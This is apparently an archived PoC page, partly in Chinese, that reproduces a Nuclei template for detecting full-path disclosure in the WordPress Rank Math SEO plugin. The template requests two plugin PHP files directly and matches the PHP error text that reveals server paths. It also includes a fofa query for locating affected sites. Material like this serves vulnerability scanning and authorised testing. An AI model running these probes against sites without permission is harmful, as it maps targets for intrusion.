---
title: 'wp-rank-math-seo-fpd: WordPress SEO Plugin Rank Math - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: developer
product: WordPress SEO Plugin Rank Math
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-rank-math-seo-fpd.yaml
biupoc_url: https://poc.biu.life/ti/S23ArTF4GXK7UmDGQtihEyXUE84bRNmOMF3ieTi0NKqw96CvdIC6QYseh0DOm6qe_ng4kP0lsJ1LzXCRJ4DJeFjHMVMuFg6VLSGxhETB8TzCvYLea4t6EK9kzEmAYA
references:
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-seo-plugin-rank-math-full-path-disclosure_28348
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-rank-math-seo-fpd.yaml
- https://s4e.io/tools/wordpress-seo-plugin-rank-math-full-path-disclosure-scanner
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20901326029
- https://cve.imfht.com/poc_detail/0233abc87e2a31c3a31f55579a05ed329ff11dad?lang=en
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.6
---

# wp-rank-math-seo-fpd: WordPress SEO Plugin Rank Math - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/S23ArTF4GXK7UmDGQtihEyXUE84bRNmOMF3ieTi0NKqw96CvdIC6QYseh0DOm6qe_ng4kP0lsJ1LzXCRJ4DJeFjHMVMuFg6VLSGxhETB8TzCvYLea4t6EK9kzEmAYA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress SEO Plugin Rank Math
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

WordPress Rank Math SEO plugin is vulnerable to full path disclosure via direct access to plugin files.

## PoC

```yaml
id: wp-rank-math-seo-fpd

info:
  name: WordPress SEO Plugin Rank Math - Full Path Disclosure
  author: ritikchaddha,DhiyaneshDK
  severity: low
  description: |
    WordPress Rank Math SEO plugin is vulnerable to full path disclosure via direct access to plugin files.
  reference:
    - https://wordpress.org/plugins/seo-by-rank-math/
  metadata:
    verified: true
    max-request: 3
    vendor: developer
    product: seo-by-rank-math
    framework: wordpress
    fofa-query: body="/wp-content/plugins/seo-by-rank-math/"
  tags: wp,wordpress,wp-plugin,fpd,rank-math,seo,exposure,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/seo-by-rank-math/vendor/developer/developer.php"
      - "{{BaseURL}}/wp-content/plugins/seo-by-rank-math/vendor/woocommerce/action-scheduler/classes/ActionScheduler_AdminView.php"

    stop-at-first-match: true

    matchers:
      - type: dsl
        dsl:
          - 'contains_all(body, "Fatal error", "Uncaught Error") || contains_all(body, "Warning:", "failed to open stream")'
          - 'status_code == 200 || status_code == 500'
          - 'contains(body, "seo-by-rank-math")'
        condition: and
# digest: 4b0a00483046022100e41b9f2f6a519d1bc45978cf8771202ebf624325f034ce49ecc9adb56b0d802f02210087ac32359b6662545b01f5182129cbd047b60aafa299d182c888644b600445fa:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-rank-math-seo-fpd-wordpress-seo-plugin-rank-math-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-rank-math-seo-fpd-wordpress-seo-plugin-rank-math-full-path-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-rank-math-seo-fpd.yaml
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-seo-plugin-rank-math-full-path-disclosure_28348
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-rank-math-seo-fpd.yaml
- https://s4e.io/tools/wordpress-seo-plugin-rank-math-full-path-disclosure-scanner
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20901326029
- https://cve.imfht.com/poc_detail/0233abc87e2a31c3a31f55579a05ed329ff11dad?lang=en
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.6
